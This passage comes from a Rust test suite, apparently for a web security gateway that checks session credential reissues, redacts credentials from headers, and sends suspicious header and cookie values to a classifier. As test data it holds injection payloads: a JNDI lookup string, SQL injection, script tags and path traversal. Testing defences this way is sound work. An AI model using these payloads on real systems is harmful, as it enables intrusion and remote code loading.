                &get("/api/search", Some("q=once1x"), Some(NEW), 3_100),
            )
            .await;
        assert!(second.forward);
        assert_eq!(fake.calls(), 1, "the allow was reused");
    }

    #[tokio::test]
    async fn a_reissue_does_not_launder_an_echo() {
        let (fake, judge, site) = rotating();
        let search = judge
            .judge(
                &site,
                &get("/api/search", Some("patientId=P-0000099"), Some(OLD), 1_000),
            )
            .await;
        assert!(search.forward);
        // The response echoes the sent id and sets the new credential on the same answer.
        judge.observe(
            &site,
            &Observation {
                issued_credential: Some(NEW),
                ..answered(
                    &search,
                    "/api/search",
                    br#"{"patientId":"P-0000099","results":[]}"#,
                    OLD,
                )
            },
        );
        fake.answer("DENY", "BENIGN");
        let object = judge
            .judge(
                &site,
                &get("/api/patients/P-0000099", None, Some(NEW), 2_000),
            )
            .await;
        assert!(!object.forward);
    }

    #[tokio::test]
    async fn a_response_that_sets_the_alias_again_keeps_the_session() {
        let (fake, judge, site) = rotating();
        let before = judge
            .judge(&site, &get("/api/patients/7", None, Some(OLD), 1_000))
            .await;
        judge.observe(&site, &reissue(OLD, NEW, "/api/ping", 200));
        // A sliding cookie: the request carries the alias and the origin sets it again.
        let summary = judge.observe(&site, &reissue(NEW, NEW, "/api/ping", 200));
        assert_eq!(summary.fresh, None);
        assert_eq!(summary.issued_session, None);
        assert_eq!(
            judge.session_count(),
            1,
            "no context opened under the alias"
        );
        let alias = judge.session_key(site.name(), NEW);
        let context = judge.session_key(site.name(), OLD);
        assert_eq!(
            judge.site(site.name()).lock().store.owner_of(&alias, 2_500),
            Some(context)
        );
        fake.answer("DENY", "BENIGN");
        for credential in [NEW, OLD] {
            let after = judge
                .judge(
                    &site,
                    &get("/api/patients/7", None, Some(credential), 3_000),
                )
                .await;
            assert!(after.forward, "{credential}");
            assert_eq!(after.record.decision_path, DecisionPath::FastAllow);
            assert_eq!(after.record.session, before.record.session);
        }
        assert_eq!(fake.calls(), 0);
        assert_eq!(judge.session_count(), 1);
    }

    /// A reissue across a boundary opens a session, so it needs room under the global limit.
    #[tokio::test]
    async fn a_reissue_that_starts_over_makes_room_globally() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let emr = site(r#","mode":"enforce""#);
        let clinic = other_site();
        {
            let entry = judge.site(clinic.name());
            let mut guard = entry.lock();
            let before = guard.store.len();
            for i in 0..(SESSIONS_MAX - 1) {
                let id = judge.session_key(clinic.name(), &format!("u-{i}"));
                let origin = judge.origin_key(&format!("10.1.{}.{}:0", i / 250, i % 250));
                guard.store.session(id, origin, 100 + i as u64);
            }
            judge.sync_store(before, &mut guard.store);
        }
        judge.observe(&emr, &list_response(OLD, 1_000_000));
        assert_eq!(judge.session_count(), SESSIONS_MAX);
        let summary = judge.observe(&emr, &reissue(OLD, NEW, "/api/logout", 200));
        assert_eq!(summary.fresh, Some(Fresh::Logout));
        assert_eq!(judge.session_count(), SESSIONS_MAX);
        let entry = judge.site(emr.name());
        let guard = entry.lock();
        let old = judge.session_key(emr.name(), OLD);
        let new = judge.session_key(emr.name(), NEW);
        assert!(guard.store.contains(&old, 2_000));
        assert!(guard.store.contains(&new, 2_000));
    }

    /// A reissue that comes with another user ends the session, and the two credentials then need
    /// sessions of their own: that needs room under the global limit too.
    #[tokio::test]
    async fn an_identity_change_with_a_reissue_makes_room_globally() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = identity_site();
        let clinic = other_site();
        {
            let entry = judge.site(clinic.name());
            let mut guard = entry.lock();
            let before = guard.store.len();
            for i in 0..(SESSIONS_MAX - 1) {
                let id = judge.session_key(clinic.name(), &format!("u-{i}"));
                let origin = judge.origin_key(&format!("10.1.{}.{}:0", i / 250, i % 250));
                guard.store.session(id, origin, 100 + i as u64);
            }
            judge.sync_store(before, &mut guard.store);
        }
        judge.observe(
            &site,
            &Observation {
                now_ms: 1_000_000,
                ..home_for(OLD, br#"{"doctor":{"id":"DR-A"},"role":"Admin"}"#)
            },
        );
        assert_eq!(judge.session_count(), SESSIONS_MAX);
        let summary = judge.observe(
            &site,
            &Observation {
                issued_credential: Some(NEW),
                now_ms: 1_000_100,
                ..home_for(OLD, br#"{"doctor":{"id":"DR-B"}}"#)
            },
        );
        assert_eq!(summary.fresh, Some(Fresh::Identity));
        assert!(
            judge.session_count() <= SESSIONS_MAX,
            "{}",
            judge.session_count()
        );
    }

    /// The headers of a request as the gateway hands them over.
    fn pairs(list: &[(&str, &str)]) -> Vec<(String, String)> {
        list.iter()
            .map(|(name, value)| ((*name).to_owned(), (*value).to_owned()))
            .collect()
    }

    /// `GET /api/patients` by the session `alice` with `headers`.
    fn with_headers(headers: &[(String, String)], now_ms: u64) -> RequestFacts<'_> {
        RequestFacts {
            headers,
            ..get("/api/patients", None, Some("alice"), now_ms)
        }
    }

    #[tokio::test]
    async fn ordinary_browser_headers_are_not_request_values() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site("");
        confirm(&judge, &site, "alice");
        let headers = pairs(&[
            ("host", "emr.test"),
            (
                "user-agent",
                "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36",
            ),
            (
                "accept",
                "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            ),
            ("accept-language", "zh-CN,zh;q=0.9,en;q=0.8"),
            ("referer", "https://emr.test/app/patients?page=2"),
            (
                "sec-ch-ua",
                "\"Chromium\";v=\"126\", \"Not;A=Brand\";v=\"24\"",
            ),
            ("if-none-match", "W/\"abc\""),
            ("cookie", "SID=alice; theme=dark; lang=zh-CN"),
        ]);
        let verdict = judge.judge(&site, &with_headers(&headers, 1_000)).await;
        assert!(verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 0);
        assert!(
            verdict
                .record
                .trace
                .values
                .iter()
                .all(|value| !value.at.starts_with("header.") && !value.at.starts_with("cookie."))
        );
    }

    #[tokio::test]
    async fn an_injected_header_or_cookie_value_is_judged_and_refused() {
        let cases = [
            ("user-agent", "${jndi:ldap://x/a}", "header.user-agent"),
            ("x-forwarded-for", "1' OR '1'='1", "header.x-forwarded-for"),
            ("referer", "https://emr.test/a?q=%27", "header.referer"),
            ("cookie", "SID=alice; theme=<script>", "cookie.theme"),
        ];
        for (name, value, at) in cases {
            let fake = FakeJev::new();
            let judge = judge(&fake);
            let site = site("");
            confirm(&judge, &site, "alice");
            let headers = pairs(&[(name, value)]);
            // Judged benign: the value went to Jev, as a header, and the request goes through.
            let verdict = judge.judge(&site, &with_headers(&headers, 1_000)).await;
            assert!(verdict.forward, "{at}");
            assert_eq!(fake.calls(), 1, "{at}");
            let state = &fake.sent()[0];
            assert!(state.contains(&format!(r#""at":"{at}""#)), "{at}: {state}");
            assert!(state.contains(r#""kind":"header""#), "{at}: {state}");
            let shown = verdict
                .record
                .trace
                .values
                .iter()
                .find(|item| item.at == at)
                .unwrap();
            assert!(!shown.verified);
            // Judged an attack: the request is refused.
            let fake = FakeJev::new();
            fake.answer("ALLOW", "ATTACK");
            let judge = self::judge(&fake);
            let site = self::site(r#","mode":"enforce""#);
            confirm(&judge, &site, "alice");
            let verdict = judge.judge(&site, &with_headers(&headers, 1_000)).await;
            assert!(!verdict.forward, "{at}");
            assert_eq!(verdict.record.decision_path, DecisionPath::JevDeny, "{at}");
        }
    }

    #[tokio::test]
    async fn headers_that_carry_credentials_never_reach_a_state_or_a_trace() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site("");
        // The session's own cookie holds a special character too, so only the exemption of the
        // credential cookie keeps it out.
        confirm(&judge, &site, "al'ice");
        // Every one of them holds a special character, so only the name keeps it out.
        let headers = pairs(&[
            ("authorization", "Bearer \"abc'def\""),
            ("proxy-authorization", "Basic 'x'"),
            ("x-api-token", "tok'en-1"),
            ("sec-fetch-site", "a'b"),
            ("if-match", "\"etag'1\""),
            ("content-type", "text/x'y"),
            ("cookie", "SID=al'ice; csrf_token=t'k; remember_me=ok"),
            // Not special, so not a value either.
            ("x-trace", "plain"),
            // The one value that is judged, to make the call that the others would show in.
            ("x-probe", "p'q"),
        ]);
        let request = RequestFacts {
            headers: &headers,
            ..get("/api/patients", None, Some("al'ice"), 1_000)
        };
        let verdict = judge.judge(&site, &request).await;
        assert_eq!(fake.calls(), 1);
        let state = fake.sent()[0].clone();
        let trace = serde_json::to_string(&verdict.record.trace).unwrap();
        for secret in [
            "abc'def", "Basic", "tok'en-1", "etag'1", "t'k", "al'ice", "x'y",
        ] {
            assert!(!state.contains(secret), "state shows {secret}: {state}");
            assert!(!trace.contains(secret), "trace shows {secret}: {trace}");
        }
        assert!(state.contains("p'q"));
    }

    #[tokio::test]
    async fn secret_query_pairs_in_a_url_header_reach_neither_a_state_nor_a_trace() {
        use crate::state::REDACTED;
        // The other pair of the same `Referer` still carries an injection, so Jev is asked about it.
        let referers = [
            "https://app.test/login?password=hunter2&note=%27",
            "https://app.test/login?note=%27&api_token=hunter2#frag",
            "https://app.test/login?pass%77ord=hunter2&note=%27",
            "https://app.test/login?note=%27#access_token=hunter2",
        ];
        for referer in referers {
            let fake = FakeJev::new();
            let judge = judge(&fake);
            let site = site("");
            confirm(&judge, &site, "alice");
            let headers = pairs(&[("referer", referer)]);
            let verdict = judge.judge(&site, &with_headers(&headers, 1_000)).await;
            assert_eq!(fake.calls(), 1, "{referer}");
            let state = fake.sent()[0].clone();
            let trace = serde_json::to_string(&verdict.record.trace).unwrap();
            for text in [&state, &trace] {
                assert!(!text.contains("hunter2"), "{referer} shown: {text}");
            }
            assert!(state.contains("header.referer"), "{state}");
            assert!(state.contains(REDACTED), "{state}");
            assert!(state.contains("note=%27"), "{state}");
        }
    }

    #[tokio::test]
    async fn a_cookie_named_like_the_session_cookie_in_another_case_is_judged() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site("");
        confirm(&judge, &site, "al'ice");
        let headers = pairs(&[("cookie", "SID=al'ice; sid=<script>alert(1)</script>")]);
        let request = RequestFacts {
            headers: &headers,
            ..get("/api/patients", None, Some("al'ice"), 1_000)
        };
        let verdict = judge.judge(&site, &request).await;
        assert_eq!(fake.calls(), 1);
        let state = fake.sent()[0].clone();
        let trace = serde_json::to_string(&verdict.record.trace).unwrap();
        for text in [&state, &trace] {
            assert!(!text.contains("al'ice"), "{text}");
        }
        assert!(state.contains("cookie.sid"), "{state}");
        assert!(state.contains("<script>"), "{state}");
    }

    #[tokio::test]
    async fn a_percent_encoded_credential_in_a_header_reaches_neither_a_state_nor_a_trace() {
        use crate::state::REDACTED;
        // The session credential repeated in a `Referer` that also carries an injection: the
        // credential holds characters that a URL encodes, and the header holds it in any of the
        // forms a client or a proxy may write it in.
        let cases = [
            ("abc+Zq9v7K2m", "abc%2BZq9v7K2m"),
            ("abc+Zq9v7K2m", "abc%2bZq9v7K2m"),
            ("abc+Zq9v7K2m", "abc%252BZq9v7K2m"),
            ("abc+Zq9v7K2m", "abc+Zq9v7K2m"),
            ("ab/c=Zq9v7K2m", "ab%2Fc%3DZq9v7K2m"),
            ("ab/c=Zq9v7K2m", "ab%2fc%3dZq9v7K2m"),
            ("a b+Zq9v7K2m", "a%20b%2BZq9v7K2m"),
        ];
        for (credential, encoded) in cases {
            let fake = FakeJev::new();
            let judge = judge(&fake);
            let site = site("");
            confirm(&judge, &site, credential);
            let referer = format!("https://app.test/page?sid={encoded}&note=%27");
            let headers = pairs(&[("referer", &referer), ("x-probe", "p'q")]);
            let request = RequestFacts {
                headers: &headers,
                ..get("/api/patients", None, Some(credential), 1_000)
            };
            let verdict = judge.judge(&site, &request).await;
            assert_eq!(fake.calls(), 1, "{encoded}");
            let state = fake.sent()[0].clone();
            let trace = serde_json::to_string(&verdict.record.trace).unwrap();
            for text in [&state, &trace] {
                assert!(!text.contains("Zq9v7K2m"), "{encoded} shown: {text}");
            }
            // The header with the credential is shown redacted, and the other value is judged.
            assert!(state.contains("header.referer"), "{state}");
            assert!(state.contains(REDACTED), "{state}");
            assert!(state.contains("p'q"), "{state}");
        }
    }

    #[tokio::test]
    async fn the_credential_header_of_a_site_is_not_read() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = SiteSpec::from_json(
            r#"{"name":"emr","hosts":["emr.test"],"origin":"http://o:1","session":{"header":"X-Auth"},
               "entries":["/login","/api/patients"]}"#,
        )
        .unwrap();
        confirm(&judge, &site, "alice'1");
        let headers = pairs(&[("x-auth", "alice'1")]);
        let verdict = judge.judge(&site, &with_headers(&headers, 1_000)).await;
        assert_eq!(verdict.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 0);
    }

    #[tokio::test]
    async fn an_allowed_header_value_is_not_asked_again_in_the_session() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site("");
        confirm(&judge, &site, "alice");
        let headers = pairs(&[("cookie", "SID=alice; theme=\"dark\"")]);
        let first = judge.judge(&site, &with_headers(&headers, 1_000)).await;
        assert_eq!(first.record.decision_path, DecisionPath::JevAllow);
        assert_eq!(fake.calls(), 1);
        // The same value on another request: it is no request value any more.
        let other = RequestFacts {
            headers: &headers,
            ..get("/api/home", None, Some("alice"), 2_000)
        };
        let second = judge.judge(&site, &other).await;
        assert_eq!(second.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 1);
        // Another value of the same cookie is judged.
        let changed = pairs(&[("cookie", "SID=alice; theme=\"light\"")]);
        let third = judge
            .judge(
                &site,
                &RequestFacts {
                    headers: &changed,
                    ..get("/api/home", None, Some("alice"), 3_000)
                },
            )
            .await;
        assert_eq!(third.record.decision_path, DecisionPath::JevAllow);
        assert_eq!(fake.calls(), 2);
    }

    #[tokio::test]
    async fn a_cached_header_allow_is_not_used_once_the_allow_cache_is_off() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let cached = site("");
        confirm(&judge, &cached, "alice");
        let headers = pairs(&[("cookie", "SID=alice; theme=\"dark\"")]);
        let request = |now| RequestFacts {
            headers: &headers,
            ..get("/api/home", None, Some("alice"), now)
        };
        judge.judge(&cached, &request(1_000)).await;
        assert_eq!(fake.calls(), 1);
        let second = judge.judge(&cached, &request(2_000)).await;
        assert_eq!(second.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 1);
        // The same site (and so the same session store) with the cache turned off: the entry the
        // cache left behind is not unexpired-and-trusted, the value goes to Jev again.
        let uncached = site(r#","advanced":{"allow_cache_minutes":0}"#);
        let third = judge.judge(&uncached, &request(3_000)).await;
        assert_eq!(third.record.decision_path, DecisionPath::JevAllow);
        assert_eq!(fake.calls(), 2);
    }

    #[tokio::test]
    async fn the_request_cache_key_covers_the_header_values() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site("");
        confirm(&judge, &site, "alice");
        let first = pairs(&[("user-agent", "a'1")]);
        let second = pairs(&[("user-agent", "a'2")]);
        judge.judge(&site, &with_headers(&first, 1_000)).await;
        assert_eq!(fake.calls(), 1);
        // The same request with another header value is not the allowed one.
        judge.judge(&site, &with_headers(&second, 2_000)).await;
        assert_eq!(fake.calls(), 2);
    }

    #[tokio::test]
    async fn a_refused_header_value_is_judged_again_on_every_request() {
        let fake = FakeJev::new();
        fake.answer("ALLOW", "ATTACK");
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        confirm(&judge, &site, "alice");
        let headers = pairs(&[("user-agent", "${jndi:ldap://x/a}")]);
        for round in 1..=3_u64 {
            let verdict = judge
                .judge(&site, &with_headers(&headers, round * 1_000))
                .await;
            assert!(!verdict.forward);
        }
        assert_eq!(fake.calls(), 3);
    }

    #[tokio::test]
    async fn a_header_value_with_encoded_special_characters_counts() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site("");
        confirm(&judge, &site, "alice");
        let headers = pairs(&[("x-note", "..%2f..%2fetc")]);
        judge.judge(&site, &with_headers(&headers, 1_000)).await;
        assert_eq!(fake.calls(), 1);
    }

    #[tokio::test]
    async fn a_long_header_value_is_judged_in_pieces() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site("");
        confirm(&judge, &site, "alice");
        let long = format!("{}'", "a".repeat(1_500));
        let headers = pairs(&[("x-long", long.as_str())]);
        judge.judge(&site, &with_headers(&headers, 1_000)).await;
        assert!(fake.calls() >= 1);
        assert!(
            fake.sent()
                .iter()
                .any(|state| state.contains(r#""part":""#))
        );
    }
}
